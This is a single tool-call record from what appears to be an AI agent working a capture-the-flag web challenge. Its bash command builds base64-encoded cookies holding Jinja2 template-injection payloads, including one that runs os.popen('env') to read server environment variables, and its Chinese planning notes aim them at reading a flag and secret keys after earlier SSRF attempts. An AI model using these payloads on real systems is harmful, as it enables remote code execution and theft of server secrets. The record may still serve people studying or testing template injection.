# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 输出多条SSTI书签cookie的base64，随后注入/list验证模板注入","directly_call_identifier":"gen_ssti_b64_cookie","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c \"import base64,json\nc1=[{'name':'{{7*7}}','url':'http://example.com'}]\nc2=[{'name':'pwn','url':'{{config}}'}]\nc3=[{'name':'pwn','url':'{{ c.__init__.__globals__[\\'os\\'].popen(\\'env\\').read() }}'}]\nfor i,c in enumerate([c1,c2,c3],1): print(i, base64.b64encode(json.dumps(c).encode()).decode())\"","timeout":10},"next_movements":[{"id":"ssrf_with_bookmarks_cookie","op":"done"},{"id":"ssrf_environ_read","op":"done"},{"id":"ssrf_http_loopback_variant","op":"done"},{"content":"name/url字段被服务端模板渲染，注入Jinja2 SSTI payload（{{7*7}}对照、{{config}}、os.popen(env)）验证模板注入与flag/密钥读取","id":"ssti_name_probe","op":"add"}]}
```

